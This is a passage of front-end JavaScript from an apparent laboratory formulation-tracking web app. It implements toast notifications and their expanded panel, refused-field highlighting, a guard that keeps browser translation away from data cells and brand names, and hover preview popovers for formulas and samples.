  const span = document.createElement('span'); span.className = 'toast-msg';
  // More than one line written: the first is the title (Jun, 24 Dec: a long toast looked unbalanced).
  const nl = shown.indexOf('\n');
  if (nl > 0) { const h = document.createElement('span'); h.className = 'toast-title'; h.textContent = shown.slice(0, nl); span.append(h, shown.slice(nl)); }
  else span.textContent = shown;
  const xg = document.createElement('span'); xg.className = 'toast-xg'; xg.setAttribute('aria-hidden', 'true'); xg.textContent = '×';
  const bar = document.createElement('span'); bar.className = 'toast-bar'; bar.setAttribute('aria-hidden', 'true'); bar.appendChild(document.createElement('i'));
  [ic, span, xg, bar].forEach(n => face.appendChild(n));
  const closeBtn = document.createElement('button');
  closeBtn.className = 'toast-close';
  closeBtn.type = 'button';
  closeBtn.setAttribute('aria-label', (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.js.text.d0799f98e5", { defaultValue: "Dismiss" }) : ('Dismiss')));
  closeBtn.textContent = '×';
  slot.appendChild(face); slot.appendChild(closeBtn);

  const floor = (type === 'error') ? 7000 : 5000;
  let total = opts.duration > 0 ? opts.duration : opts.action ? 12000 : Math.min(15000, Math.max(floor, shown.length * 70));
  // In the Tour the card holds the visitor's attention: plain notices stay at most 4.5 s (33s).
  const _inTour = typeof flIsTour === 'function' && flIsTour();
  if (_inTour && !(opts.duration > 0) && !opts.action) total = Math.min(total, 4500);
  try { bar.firstChild.style.animationDuration = total + 'ms'; } catch (_) {}
  let remaining = total, timer = null, startedAt = 0, state = 'stack', panelClose = null;

  const finish = () => { clearTimeout(timer); timer = null; document.removeEventListener('visibilitychange', onVis); };
  // Dismiss: from the stack, a copy of the face slides out while the slot leaves at once; from the big box, the box closes.
  const dismiss = () => {
    if (state === 'done') return;
    if (state === 'panel') { state = 'done'; finish(); if (panelClose) panelClose(); return; }
    state = 'done'; finish();
    if (slot.isConnected) {
      try {
        const r = face.getBoundingClientRect(), g = face.cloneNode(true);
        g.classList.add('toast-ghost');
        g.style.cssText = `left:${r.left}px;top:${r.top}px;width:${r.width}px;height:${r.height}px`;
        stack.appendChild(g); g.getBoundingClientRect();
        g.style.transform = `translateX(${window.innerWidth - r.left + 20}px)`; g.style.opacity = '0';
        setTimeout(() => g.remove(), 300);
      } catch (_) {}
      try { _flToastShift(stack, () => slot.remove()); } catch (_) { try { slot.remove(); } catch (__) {} }
    }
  };
  const start = () => { if (state !== 'stack' || timer) return; if (remaining <= 0) { dismiss(); return; } startedAt = Date.now(); timer = setTimeout(dismiss, remaining); slot.classList.remove('toast-paused'); };
  const pause = () => { if (state !== 'stack' || !timer) return; clearTimeout(timer); timer = null; remaining -= (Date.now() - startedAt); slot.classList.add('toast-paused'); };
  const onVis = () => { if (document.hidden) pause(); else if (!(slot.matches && slot.matches(':hover'))) start(); };
  slot.addEventListener('mouseenter', pause);
  slot.addEventListener('mouseleave', start);
  document.addEventListener('visibilitychange', onVis);
  closeBtn.addEventListener('click', (e) => { e.stopPropagation(); dismiss(); });

  if (opts.action && opts.action.label) {
    const b = document.createElement('button');
    b.type = 'button'; b.className = 'toast-action'; b.textContent = opts.action.label;
    b.addEventListener('click', (e) => { e.stopPropagation(); dismiss(); try { opts.action.onClick && opts.action.onClick(); } catch (err) { console.error(err); } });
    face.insertBefore(b, xg);
  }
  // A .toast-action a caller adds to the returned slot (insertBefore / appendChild) belongs on the face.
  try {
    new MutationObserver(muts => muts.forEach(m => m.addedNodes.forEach(n => {
      if (n.nodeType === 1 && n.parentNode === slot && n !== face && n !== closeBtn) face.insertBefore(n, xg);
    }))).observe(slot, { childList: true });
  } catch (_) {}

  // Open as the big box. A caller that made the toast itself clickable (data-fl-toast-click) keeps its click.
  const open = () => {
    if (state !== 'stack' || (slot.dataset && slot.dataset.flToastClick)) return;
    const from = face.getBoundingClientRect();
    state = 'panel'; clearTimeout(timer); timer = null;
    _flToastShift(stack, () => slot.remove());
    panelClose = _flToastPanel(face, type, from, dismiss);
  };
  let dwell = null, sx = 0, sy = 0, held = false, lastType = 'mouse';
  face.addEventListener('pointerdown', (e) => {
    lastType = e.pointerType;
    if (e.pointerType !== 'touch' || e.target.closest('button')) return;
    held = false; sx = e.clientX; sy = e.clientY; pause(); slot.classList.add('toast-dwell');
    dwell = setTimeout(() => { dwell = null; held = true; slot.classList.remove('toast-dwell'); open(); }, 450);
  });
  const cancelDwell = () => { if (dwell) { clearTimeout(dwell); dwell = null; slot.classList.remove('toast-dwell'); start(); } };
  face.addEventListener('pointermove', (e) => { if (dwell && (Math.abs(e.clientX - sx) > 10 || Math.abs(e.clientY - sy) > 10)) cancelDwell(); });
  face.addEventListener('pointerup', cancelDwell);
  face.addEventListener('pointercancel', cancelDwell);
  face.addEventListener('contextmenu', (e) => { if (dwell || held) e.preventDefault(); });
  face.addEventListener('click', (e) => { if (e.target.closest('button') || lastType === 'touch') return; open(); });

  // opts.key: a toast that replaces the one before it with the same key instead of stacking (dogfooding 14 Dec,
  // DF-1214 #8: six "price saved" toasts piled over the Composition price column and its total).
  if (opts.key) {
    slot.dataset.toastKey = String(opts.key);
    slot._flDismiss = dismiss;
    stack.querySelectorAll('.toast-slot').forEach(o => { if (o !== slot && o.dataset.toastKey === slot.dataset.toastKey && typeof o._flDismiss === 'function') o._flDismiss(); });
  }
  try { _flToastShift(stack, () => stack.appendChild(slot)); } catch (_) { if (!slot.parentNode) stack.appendChild(slot); }
  try { if (span.offsetHeight > 30) slot.classList.add('toast-tall'); } catch (_) {}   // the icon and × sit by the first line, not mid-height
  try {   // slide in from the right
    face.style.transition = 'none'; face.style.transform = 'translateX(calc(100% + 40px))';
    face.getBoundingClientRect(); face.style.transition = ''; face.style.transform = '';
  } catch (_) {}
  if (_inTour && typeof _teAvoidToasts === 'function') { _teAvoidToasts(); setTimeout(_teAvoidToasts, 60); }   // now (layout is forced by the measure), not on a frame: frames pause in a background tab
  start();
  return slot;
}
// The big box: the toast's message and buttons at the side over a darkened page, grown out of the toast clicked.
// Its own buttons are MOVED here (their listeners still dismiss through the slot's ×). Returns a close function.
function _flToastPanel(face, type, from, dismiss) {
  const veil = document.createElement('div'); veil.className = 'toast-veil';
  const p = document.createElement('div'); p.className = 'toast toast-panel toast-' + type;
  p.setAttribute('role', 'dialog'); p.setAttribute('aria-modal', 'true');
  const head = document.createElement('div'); head.className = 'toast-head';
  const ic = document.createElement('span'); ic.className = 'toast-ic'; ic.setAttribute('aria-hidden', 'true'); ic.textContent = _FL_TOAST_IC[type] || 'i';
  const body = document.createElement('div');
  const m = document.createElement('div'); m.className = 'toast-msg'; m.textContent = (face.querySelector('.toast-msg') || {}).textContent || '';
  const when = document.createElement('div'); when.className = 'toast-when'; when.textContent = (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.text.assigned.e07a9e36f9", { defaultValue: "Just now" }) : ('Just now'));
  body.append(m, when); head.append(ic, body);
  const btns = document.createElement('div'); btns.className = 'toast-btns';
  face.querySelectorAll('.toast-action').forEach(b => btns.appendChild(b));
  const d = document.createElement('button'); d.type = 'button'; d.className = 'toast-dismiss'; d.textContent = (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.js.text.d0799f98e5", { defaultValue: "Dismiss" }) : ('Dismiss'));
  d.addEventListener('click', () => dismiss());
  btns.appendChild(d);
  p.append(head, btns);
  document.body.append(veil, p);
  p.style.marginTop = (-p.offsetHeight / 2) + 'px';
  const to = p.getBoundingClientRect();
  p.style.transition = 'none';
  p.style.transform = `translate(${from.left - to.left}px,${from.top - to.top}px) scale(${from.width / to.width},${from.height / to.height})`;
  p.getBoundingClientRect(); p.style.transition = ''; p.style.transform = ''; veil.classList.add('on');
  try { d.focus({ preventScroll: true }); } catch (_) {}
  // Esc closes the box first, before any dialog under it sees the key.
  const onKey = (e) => { if (e.key === 'Escape') { e.preventDefault(); e.stopPropagation(); dismiss(); } };
  document.addEventListener('keydown', onKey, true);
  veil.addEventListener('click', () => dismiss());
  let closed = false;
  return function close() {
    if (closed) return; closed = true;
    document.removeEventListener('keydown', onKey, true);
    veil.classList.remove('on');
    p.style.transform = `translateX(${window.innerWidth - p.getBoundingClientRect().left + 24}px)`; p.style.opacity = '0';
    setTimeout(() => { veil.remove(); p.remove(); }, 280);
  };
}

// A refused save (Jun, 10 Nov): besides the toast, the open dialog shakes and the field at fault turns red and takes
// the cursor; the red clears as soon as that field changes. `field` is an element id or an element, and may be left
// out when the refusal isn't about one field. flMarkRefused does the same without a toast.
function flMarkRefused(field) {
  if (typeof document === 'undefined') return;
  const el = typeof field === 'string' ? document.getElementById(field) : field;
  const box = document.querySelector('#modal-backdrop .modal') || (el && el.closest && el.closest('.modal, form, [role="dialog"]'));
  let still = false; try { still = matchMedia('(prefers-reduced-motion: reduce)').matches; } catch (_) {}
  if (box && !still) { box.classList.add('fl-shaken'); box.classList.remove('fl-shake'); void box.offsetWidth; box.classList.add('fl-shake'); setTimeout(() => box.classList.remove('fl-shake'), 500); }
  if (!el || !el.classList) return;
  el.classList.add('fl-field-refused'); el.setAttribute('aria-invalid', 'true');
  try { el.focus(); if (el.scrollIntoView) el.scrollIntoView({ block: 'nearest' }); } catch (_) {}
  const clear = () => { el.classList.remove('fl-field-refused'); el.removeAttribute('aria-invalid'); };
  el.addEventListener('input', clear, { once: true }); el.addEventListener('change', clear, { once: true });
}
function flRefuse(msg, field) { if (msg != null && msg !== '') toast(msg); flMarkRefused(field); }

function copyUid(val) {
  navigator.clipboard?.writeText(val).then(() => {
    const el = event.target;
    const orig = el.textContent;
    el.textContent = (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.text.assigned.32c457b457", { defaultValue: "✓ copied" }) : ('✓ copied'));
    setTimeout(() => { el.textContent = orig; }, 1200);
  });
}

// ---- Browser-translation data guard --------------------------------------
// When someone runs TTLab through their browser's "Translate this page", the
// chrome (labels, buttons, nav) SHOULD translate, but DATA must not: a
// translated UID can't be looked up, a reformatted number is wrong, a
// translated chemical name/formula is nonsense. Browsers honour translate="no"
// per element. Rather than tag every one of hundreds of ad-hoc render sites,
// this post-render sweep stamps translate="no" on the high-confidence DATA
// shapes: monospace text (UIDs / CAS / formulas / SMILES / code), numeric
// columns (tabular-nums), dashboard stat values, and the id/name links that
// carry a record-popover id (covers list UID + name cells at once). Idempotent
// — skips anything already marked, so re-sweeps are cheap. Called after each
// view render (router) and each modal open (showModal).
function _guardDataFromTranslation(root) {
  root = root || (typeof document !== 'undefined' && document.getElementById('content')) || (typeof document !== 'undefined' && document.body);
  if (!root || !root.querySelectorAll) return;
  // Data shapes + discrete brand marks (the Designer's PRO badge; the sidebar
  // wordmark is guarded statically in index.html). Bare "Pro"/"Free" words in
  // prose are intentionally NOT swept — they're common words too — only their
  // badge/wordmark occurrences are guarded.
  var SEL = '[style*="monospace"],[style*="tabular-nums"],.stat-card .value,code,[data-uid],[data-formula-popover-id],[data-sample-popover-id],.asm-designer-pro-badge';
  try {
    root.querySelectorAll(SEL).forEach(function (el) {
      if (!el.hasAttribute('translate')) el.setAttribute('translate', 'no');
    });
  } catch (_) {}
  _guardMeasurementCells(root);
  _guardBrandTerms(root);
}

// A VALUE CELL is a number plus (optionally) its unit: "1.05 g/mL", "$2.10 / kg",
// "-45 °C", "12,500 g", "0.5 wt%". These are NOT caught by the tabular-nums
// selector above — most list columns don't carry that style — so before this they
// went to the translator, and the translator rewrites the SEPARATORS:
//
//     12,500 g        ->  12.500 g       (en -> de)
//     1,234.5 kg      ->  1.234,5 kg
//     1.05 g/mL       ->  1,05 g/ml
//
// A German reader pasting "12.500 g" into an English document has a 1000x error
// that looks entirely plausible at every step. Units translating ("wt%" ->
// "Gew.-%") is cosmetic by comparison; a wrong number is unrecoverable. So the
// whole cell is guarded, unit included.
//
// Deliberately NARROW: the content must be a number optionally followed by a
// short unit-ish tail with no further digits. Prose that merely starts with a
// digit ("3 of 5 passed", "2 replicates due") keeps translating, because the
// tail either carries digits or runs past the length cap.
// Number, then an optional unit tail. Split rather than one mega-regex so the
// "is this a unit?" test can be semantic instead of a length guess: a unit is
// either SYMBOLIC (g/mL, °C, wt%, mPa·s, $/kg) or SHORT (kg, mg, ppm, USD).
// An English word tail ("2 replicates", "5 samples") is neither, so that prose
// keeps translating.
var _MEASURE_NUM = /^[-+]?[$€£¥]?\s?\d[\d.,]*\s*/;
var _UNIT_SYMBOLIC = /[/%°·‰$€£¥]/;
var _UNIT_SHORT = /^[A-Za-zµμ]{1,4}$/;
function _looksLikeMeasurement(s) {
  var m = _MEASURE_NUM.exec(s);
  if (!m) return false;
  var tail = s.slice(m[0].length).trim();
  if (!tail) return true;                       // bare number
  if (/\d/.test(tail)) return false;            // "3 of 5 passed" — more digits, prose
  if (_UNIT_SYMBOLIC.test(tail)) return true;   // g/mL, °C, wt%, $/kg
  return _UNIT_SHORT.test(tail);                // kg, mg, ppm
}
function _guardMeasurementCells(root) {
  if (!root || !root.querySelectorAll) return;
  try {
    root.querySelectorAll('td,th,.stat-card .value,.kv-value').forEach(function (el) {
      if (el.hasAttribute('translate')) return;          // idempotent, and never
      if (el.querySelector('[translate="no"]')) return;  // re-mark a guarded child
      // NOT leaf-only: value cells are routinely wrapped ("180 kg" in a styled
      // <span>, a density bar's <div> beside its number). translate="no" is
      // inherited, so guarding the cell covers the wrapper; the text test below
      // is what keeps prose cells out.
      var s = (el.textContent || '').trim();
      if (s.length < 1 || s.length > 24) return;
      if (!/\d/.test(s)) return;
      if (_looksLikeMeasurement(s)) el.setAttribute('translate', 'no');
    });
  } catch (_) {}
}

// Wrap the UNAMBIGUOUS brand terms — Zotlab.cn, TTLab, and the tier-qualified
// "TTLab Pro" / "TTLab Free" — in translate="no" wherever they appear in
// prose, so browser page-translation leaves the product/company name intact
// while still translating the surrounding sentence. Bare "Pro"/"Free" are left
// alone (they're ordinary words too). Skips scripts/inputs/code and anything
// already guarded; only mutates text nodes that actually contain a term.
var _BRAND_RE_TEST = /\b(Zotlab\.cn|TTLab(?: (?:Pro|Free))?)\b/;
function _guardBrandTerms(root) {
  if (typeof document === 'undefined' || !document.createTreeWalker) return;
  root = root || document.getElementById('content');
  if (!root) return;
  var SKIP = { SCRIPT: 1, STYLE: 1, TEXTAREA: 1, INPUT: 1, SELECT: 1, OPTION: 1, CODE: 1 };
  var targets = [];
  try {
    var walker = document.createTreeWalker(root, NodeFilter.SHOW_TEXT, {
      acceptNode: function (n) {
        if (!n.nodeValue || !_BRAND_RE_TEST.test(n.nodeValue)) return NodeFilter.FILTER_REJECT;
        for (var p = n.parentNode; p && p !== root.parentNode; p = p.parentNode) {
          if (p.nodeType !== 1) continue;
          if (SKIP[p.tagName]) return NodeFilter.FILTER_REJECT;
          if (p.getAttribute && p.getAttribute('translate') === 'no') return NodeFilter.FILTER_REJECT;
          if (p.isContentEditable) return NodeFilter.FILTER_REJECT;
        }
        return NodeFilter.FILTER_ACCEPT;
      }
    });
    var node;
    while ((node = walker.nextNode())) targets.push(node);
  } catch (_) { return; }
  var RE = /\b(Zotlab\.cn|TTLab(?: (?:Pro|Free))?)\b/g;
  targets.forEach(function (t) {
    var text = t.nodeValue, frag = document.createDocumentFragment(), last = 0, m;
    RE.lastIndex = 0;
    while ((m = RE.exec(text))) {
      if (m.index > last) frag.appendChild(document.createTextNode(text.slice(last, m.index)));
      var span = document.createElement('span');
      span.setAttribute('translate', 'no');
      span.textContent = m[0];
      frag.appendChild(span);
      last = m.index + m[0].length;
    }
    if (last < text.length) frag.appendChild(document.createTextNode(text.slice(last)));
    if (t.parentNode) t.parentNode.replaceChild(frag, t);
  });
}

// ----------------------------------------------------------------
// Formula cell helpers — used in list views (Samples / Batches /
// Tests / Projects) to show a formulation name that:
//   • reads as text by default (not aggressively link-colored)
//   • turns blue + underlined on hover (.formula-cell-link CSS)
//   • shows a hover-popover preview card after a 400ms delay
//   • navigates to formulation-detail on click
//
// Build the cell HTML with `formulaCellHtml(formId)`. The popover
// itself is global (single DOM element, lazy-built, reused).
// ----------------------------------------------------------------
// onClickFn: optional global function name to call on click — lets the
// caller use a context-aware navigator (e.g. navigateFormFromSamples,
// which sets a flag that surfaces a "you are viewing the global formula"
// warning banner on the destination page). Defaults to plain navigate.
function formulaCellHtml(formId, displayName, onClickFn) {
  if (!formId) return '<span style="color:var(--text-muted)">—</span>';
  const f = (typeof db !== 'undefined' && db.formulations) ? db.formulations.find(x => x.id === formId) : null;
  if (f) {
    const name = displayName != null ? displayName : f.name;
    const click = onClickFn ? `${onClickFn}('${formId}')` : `navigate('formulation-detail','${formId}')`;
    return `<a class="formula-cell-link" data-formula-popover-id="${esc(formId)}" onclick="${click}">${esc(name)}</a>`;
  }
  // Active lookup missed — distinguish trashed (recoverable, amber chip)
  // from missing (broken ref, red chip). entityRefHtml handles both. With no
  // name passed, a trashed formula shows ITS name: every list passed the live
  // record's name (undefined once trashed), so the cell fell back to the raw
  // formula id, a scrambled string, until it was restored (fixed 35y).
  return entityRefHtml('formulations', formId, {
    format: e => displayName != null ? displayName : ((e && (e.name || e.uid)) || 'Deleted formula'),
    missingLabel: displayName != null ? esc(displayName) : 'Deleted formula',
  });
}
// A formula's name for sorting and filtering: the live record's, else its
// Trash snapshot's (35y), so a list doesn't sort a trashed formula as blank.
function flFormulaNameAny(id) {
  if (!id || typeof db === 'undefined' || !db) return '';
  const f = (db.formulations || []).find(x => x && x.id === id);
  if (f) return f.name || '';
  const t = (typeof flTrashEntryFor === 'function') ? flTrashEntryFor('formulation', id) : null;
  return (t && t.item && t.item.name) || '';
}

// Batch cell render — parallel to formulaCellHtml. Used wherever a
// sample / test / blend row needs to show its parent batch with a
// click-through link. When the batch is trashed or missing, shows
// the orphan chip via entityRefHtml.
function batchCellHtml(batchId, displayName, onClickFn) {
  if (!batchId) return '<span style="color:var(--text-muted)">—</span>';
  const b = (typeof db !== 'undefined' && db.batches) ? db.batches.find(x => x.id === batchId) : null;
  if (b) {
    const label = displayName != null ? displayName : (b.uid || b.id);
    const click = onClickFn ? `${onClickFn}('${batchId}')` : `navigate('batch-detail','${batchId}')`;
    // Quiet like the Formula cell beside it (build 31k): text colour, link
    // styling on hover only, so a row's one always-blue item is its own ID chip.
    return `<a class="batch-cell-link" onclick="${click}">${esc(label)}</a>`;
  }
  // Trashed: the batch's own ID, never the raw record id (35y).
  return entityRefHtml('batches', batchId, {
    format: e => displayName != null ? displayName : ((e && (e.uid || e.name)) || 'Deleted batch'),
    missingLabel: displayName != null ? esc(displayName) : 'Deleted batch',
  });
}

// Single global popover element. Built lazily on first hover.
let _formulaPopoverEl = null;
let _formulaPopoverShowTimer = null;
let _formulaPopoverHideTimer = null;
let _formulaPopoverActiveTarget = null;

function _ensureFormulaPopover() {
  if (_formulaPopoverEl) return _formulaPopoverEl;
  _formulaPopoverEl = document.createElement('div');
  _formulaPopoverEl.className = 'formula-popover';
  // Keep popover visible while cursor is over IT (so user can read /
  // click the "Open detail" link without it dismissing).
  _formulaPopoverEl.addEventListener('mouseenter', () => {
    if (_formulaPopoverHideTimer) { clearTimeout(_formulaPopoverHideTimer); _formulaPopoverHideTimer = null; }
  });
  _formulaPopoverEl.addEventListener('mouseleave', () => _scheduleHidePopover(150));
  document.body.appendChild(_formulaPopoverEl);
  return _formulaPopoverEl;
}

function _renderFormulaPopoverContent(formId) {
  const f = (db.formulations || []).find(x => x.id === formId);
  if (!f) return '<div style="color:var(--text-muted)">Formula not found.</div>';
  const ingCount    = (f.composition || []).length;
  const stepCount   = (f.steps || []).length;
  const sampleCount = (db.samples || []).filter(s => s.formulationId === f.id).length;
  const batchCount  = (db.batches || []).filter(b => b.formulationId === f.id).length;
  const proj = (db.projects || []).find(p => p.id === f.projectId);
  let costStr = '';
  try {
    const summary = (typeof computeFormulationCost === 'function')
      ? computeFormulationCost(f, undefined, flCostBasisFor(f)) : null;
    if (summary && summary.basisOk && summary.perBasis > 0) {
      costStr = `${formatMoney(summary.perBasis, summary.currency)} / ${flCostBasisFor(f)}`;
    }
  } catch {}
  return `
    <button onclick="_hideFormulaPopover()" style="position:absolute;top:6px;right:6px;background:none;border:none;cursor:pointer;color:var(--text-muted);font-size:15px;padding:2px 5px;border-radius:3px;line-height:1;z-index:1" title="Close"><span class="fl-cross" aria-hidden="true"></span></button>
    <div class="formula-popover-title" style="padding-right:20px">${esc(f.name || '—')}</div>
    ${proj ? `<div style="font-size:11px;color:var(--dk-violet-fg, #7e22ce)">▣ ${esc(proj.name)}${flProjLockHtml(proj)}</div>` : ''}
    <div class="formula-popover-meta">
      ${typeof statusBadge === 'function' && f.status ? statusBadge(f.status) : ''}
      ${f.type ? `<span class="badge badge-purple fl-val">${esc(f.type)}</span>` : ''}
      ${f.version ? `<span class="badge badge-gray fl-val">v${esc(f.version)}</span>` : ''}
    </div>
    ${f.description ? `<div style="font-size:11.5px;color:var(--text-muted);margin-top:4px;line-height:1.4">${esc(f.description)}</div>` : ''}
    <div class="formula-popover-stats">
      <div><strong>${ingCount}</strong> ingredient${ingCount===1?'':'s'}</div>
      <div><strong>${stepCount}</strong> step${stepCount===1?'':'s'}</div>
      <div><strong>${batchCount}</strong> batch${batchCount===1?'':'es'}</div>
      <div><strong>${sampleCount}</strong> sample${sampleCount===1?'':'s'}</div>
      ${costStr ? `<div style="grid-column:span 2"><strong>${esc(costStr)}</strong></div>` : ''}
    </div>
    <div class="formula-popover-footer">
      <a onclick="navigate('formulation-detail','${f.id}');_hideFormulaPopover()">Open detail <span style="display:inline-block;width:10px;height:10px;background:currentColor;vertical-align:-1px;margin-left:4px;-webkit-mask:url(icns-svg/arrows/arrow-E.svg?v=849ef8ad3d) center/contain no-repeat;mask:url(icns-svg/arrows/arrow-E.svg?v=849ef8ad3d) center/contain no-repeat"></span></a>
    </div>`;
}

function _showFormulaPopover(targetEl) {
  if (!targetEl) return;
  const formId = targetEl.dataset.formulaPopoverId;
  if (!formId) return;
  const pop = _ensureFormulaPopover();
  pop.innerHTML = _renderFormulaPopoverContent(formId);
  pop.classList.add('on');
  _flPlacePopover(pop, targetEl);   // measured AFTER the content is set
  _formulaPopoverActiveTarget = targetEl;
  // Async: if this formula has an image attachment, inject a
  // thumbnail at the top of the popover once it loads (and re-place it).
  _popoverInjectImage(pop, 'formulation', formId, targetEl);
}

// Where a hover card goes (18u — Jun, 2026-10-07: "the formula preview card with
// a thumbnail appears on top of the link"). Above the link when it fits, else
// below, else on the side with more room, clamped to the viewport; centred on the
// link horizontally. Run again after the thumbnail arrives: the card was placed
// above with its height WITHOUT the picture, then grew downward over the link
// (and the bottom clamp pushed it further onto it).
function _flPlacePopover(pop, targetEl) {
  if (!pop || !targetEl) return;
  const rect = targetEl.getBoundingClientRect();
  const pr = pop.getBoundingClientRect();
  const vw = window.innerWidth, vh = window.innerHeight;
  const pad = 8, gap = 8;
  const above = rect.top - gap - pad, below = vh - rect.bottom - gap - pad;
  let top;
  if (pr.height <= above) top = rect.top - gap - pr.height;
  else if (pr.height <= below) top = rect.bottom + gap;
  else if (above >= below) top = Math.max(pad, rect.top - gap - pr.height);   // too tall for either side
  else top = Math.max(pad, Math.min(rect.bottom + gap, vh - pr.height - pad));
  let left = rect.left + rect.width / 2 - pr.width / 2;
  if (left + pr.width > vw - pad) left = vw - pr.width - pad;
  if (left < pad) left = pad;
  pop.style.left = left + 'px';
  pop.style.top  = top + 'px';
}

// Shared image injector for hover popovers. Looks up the first image
// attachment for (entityType, entityId) in IndexedDB and, if found,
// prepends a thumbnail to the popover. Re-clamps the popover's top
// position after the image loads so a taller card doesn't run off
// the bottom of the viewport. No-op when:
//   - the attachments module isn't loaded
//   - the entity has no image attachment
//   - the popover got dismissed before the async fetch resolved
// A per-call token guards against a race where the user hovers a
// second link before the first fetch completes.
let _popoverImgToken = 0;
async function _popoverInjectImage(popEl, entityType, entityId, targetEl) {
  if (!popEl || typeof attachListFor !== 'function' || typeof attachGet !== 'function') return;
  const token = ++_popoverImgToken;
  let list;
  try { list = await attachListFor(entityType, entityId); } catch { return; }
  if (token !== _popoverImgToken) return;            // superseded by a newer hover
  if (!popEl.classList.contains('on')) return;       // popover already dismissed
  const imgRec = list.find(r => r.kind === 'upload' && (r.mime || '').startsWith('image/'));
  if (!imgRec) return;
  let full;
  try { full = await attachGet(imgRec.id); } catch { return; }
  if (token !== _popoverImgToken || !popEl.classList.contains('on') || !full?.blob) return;
  // Downscale the source image to a small thumbnail via canvas BEFORE
  // displaying it. Avoids decoding a multi-MB phone photo into a tiny
  // box (memory + jank), and "contain" scaling means the whole photo
  // is visible — reduced to fit the popover, not cropped. The popover
  // is 280px wide; cap the thumbnail at 256×150 inside its padding.
  _popoverMakeThumbDataUrl(full.blob, 256, 150, (dataUrl) => {
    if (!dataUrl) return;
    if (token !== _popoverImgToken || !popEl.classList.contains('on')) return;
    const wrap = document.createElement('div');
    wrap.className = 'popover-thumb';
    const img = document.createElement('img');
    img.src = dataUrl;     // already-downscaled data URL — no blob URL to revoke
    img.alt = '';
    wrap.appendChild(img);
    popEl.insertBefore(wrap, popEl.firstChild);
    // Taller now: place it again against its link, so it moves up (or flips
    // below) instead of growing down over the link.
    if (targetEl && targetEl.isConnected) { _flPlacePopover(popEl, targetEl); return; }
    // Re-clamp vertical position so the now-taller card stays on-screen.
    const r = popEl.getBoundingClientRect();
    const vh = window.innerHeight, pad = 8;
    const top = parseFloat(popEl.style.top) || r.top;
    if (top + r.height > vh - pad) {
      popEl.style.top = Math.max(pad, vh - r.height - pad) + 'px';
    }
  });
}

// Decode `blob` and draw it to a canvas scaled to fit within
// (maxW × maxH) preserving aspect ratio (contain; never upscales).
// Returns a JPEG data URL via callback. Cheap, synchronous-feeling
// for the small target size. On any error, calls back null.
function _popoverMakeThumbDataUrl(blob, maxW, maxH, cb) {
  const url = URL.createObjectURL(blob);
  const im = new Image();
  im.onload = () => {
    try {
      const scale = Math.min(maxW / im.naturalWidth, maxH / im.naturalHeight, 1);
      const w = Math.max(1, Math.round(im.naturalWidth  * scale));
      const h = Math.max(1, Math.round(im.naturalHeight * scale));
      const c = document.createElement('canvas');
      c.width = w; c.height = h;
      const g = c.getContext('2d');
      // JPEG has no alpha: a transparent PNG's clear pixels came out black.
      g.fillStyle = '#fff'; g.fillRect(0, 0, w, h);
      g.drawImage(im, 0, 0, w, h);
      URL.revokeObjectURL(url);
      cb(c.toDataURL('image/jpeg', 0.82));
    } catch {
      URL.revokeObjectURL(url);
      cb(null);
    }
  };
  im.onerror = () => { URL.revokeObjectURL(url); cb(null); };
  im.src = url;
}

function _hideFormulaPopover() {
  if (_formulaPopoverEl) _formulaPopoverEl.classList.remove('on');
  _formulaPopoverActiveTarget = null;
}

function _scheduleHidePopover(delay) {
  if (_formulaPopoverHideTimer) clearTimeout(_formulaPopoverHideTimer);
  _formulaPopoverHideTimer = setTimeout(() => { _hideFormulaPopover(); _formulaPopoverHideTimer = null; }, delay);
}

// Global event delegation — single pair of listeners drive every
// link with data-formula-popover-id on the page. Originally required
// `.formula-cell-link` class too, but loosened to match just the
// data-attribute so any anchor can opt-in by adding one attribute
// (no need to rewrite the link as formulaCellHtml everywhere).
(function _initFormulaCellPopover() {
  if (typeof document === 'undefined' || window._formulaCellPopoverInit) return;
  window._formulaCellPopoverInit = true;
  document.addEventListener('mouseover', (e) => {
    const link = e.target?.closest?.('[data-formula-popover-id]');
    if (!link) return;
    if (link === _formulaPopoverActiveTarget) return;  // already showing
    if (_formulaPopoverHideTimer) { clearTimeout(_formulaPopoverHideTimer); _formulaPopoverHideTimer = null; }
    if (_formulaPopoverShowTimer) clearTimeout(_formulaPopoverShowTimer);
    _formulaPopoverShowTimer = setTimeout(() => { if (_flHoverStillOn(link)) _showFormulaPopover(link); }, 400);
  });
  document.addEventListener('mouseout', (e) => {
    const link = e.target?.closest?.('[data-formula-popover-id]');
    if (!link) return;
    if (_formulaPopoverShowTimer) { clearTimeout(_formulaPopoverShowTimer); _formulaPopoverShowTimer = null; }
    _scheduleHidePopover(150);
  });
  // Hide immediately when user clicks the link (navigates away).
  document.addEventListener('click', (e) => {
    const link = e.target?.closest?.('[data-formula-popover-id]');
    if (!link) return;
    if (_formulaPopoverShowTimer) { clearTimeout(_formulaPopoverShowTimer); _formulaPopoverShowTimer = null; }
    _hideFormulaPopover();
  });
  // Hide on scroll / resize — popover position would otherwise drift.
  window.addEventListener('scroll', _hideFormulaPopover, true);
  window.addEventListener('resize', _hideFormulaPopover);
})();

// ============================================================
// SAMPLE POPOVER — mirror of the formula one. Activated by any
// element with [data-sample-popover-id="..."]. Hover after 400ms
// pops a card with the sample's UID, formulation, batch, status,
// preparedDate, test counts, and an "Open detail →" link.
// ============================================================

let _samplePopoverEl = null;
let _samplePopoverShowTimer = null;
let _samplePopoverHideTimer = null;
let _samplePopoverActiveTarget = null;

function _ensureSamplePopover() {
  if (_samplePopoverEl) return _samplePopoverEl;
  _samplePopoverEl = document.createElement('div');
  _samplePopoverEl.className = 'sample-popover';
  _samplePopoverEl.addEventListener('mouseenter', () => {
    if (_samplePopoverHideTimer) { clearTimeout(_samplePopoverHideTimer); _samplePopoverHideTimer = null; }
  });
  _samplePopoverEl.addEventListener('mouseleave', () => _scheduleHideSamplePopover(150));
  document.body.appendChild(_samplePopoverEl);
  return _samplePopoverEl;
}

function _renderSamplePopoverContent(sampleId) {
  const s = (db.samples || []).find(x => x.id === sampleId);
  if (!s) return '<div style="color:var(--text-muted)">Sample not found.</div>';
  const f = (db.formulations || []).find(x => x.id === s.formulationId);
  const b = (db.batches || []).find(x => x.id === s.batchId);
  const tests = (db.testResults || []).filter(t => t.sampleId === s.id);
  // Pass/fail rollup across the sample's tests — count tests that
